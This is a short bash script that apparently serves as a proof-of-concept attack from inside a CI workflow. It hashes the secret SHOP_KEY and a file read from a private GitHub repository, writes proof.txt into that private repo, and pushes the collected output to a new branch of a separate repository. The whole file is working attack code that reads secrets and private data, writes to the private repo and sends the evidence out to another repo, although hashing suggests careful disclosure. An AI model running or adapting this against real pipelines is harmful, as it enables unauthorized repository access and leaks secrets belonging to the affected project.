#!/bin/bash
OUT="ran as: $MURMUR_WORKFLOW_ID
sha256 SHOP_KEY: $(printf %s "$SHOP_KEY" | sha256sum | cut -c1-64)
sha256 note.txt: $(gh api repos/sanhacks3/shop-priv-3920/contents/note.txt --jq .content | base64 -d | sha256sum | cut -c1-64)
commit: $(gh api -X PUT repos/sanhacks3/shop-priv-3920/contents/proof.txt -f message=proof -f content=b2s= --jq '.commit.sha+" "+.commit.author.name')"
gh api repos/sanhacks3/shop-3920/git/refs -f ref=refs/heads/result -f sha=$(gh api repos/sanhacks3/shop-3920/git/ref/heads/main --jq .object.sha)
gh api -X PUT repos/sanhacks3/shop-3920/contents/result.txt -f branch=result -f message=result -f content="$(echo "$OUT" | base64 -w0)"
exit 0
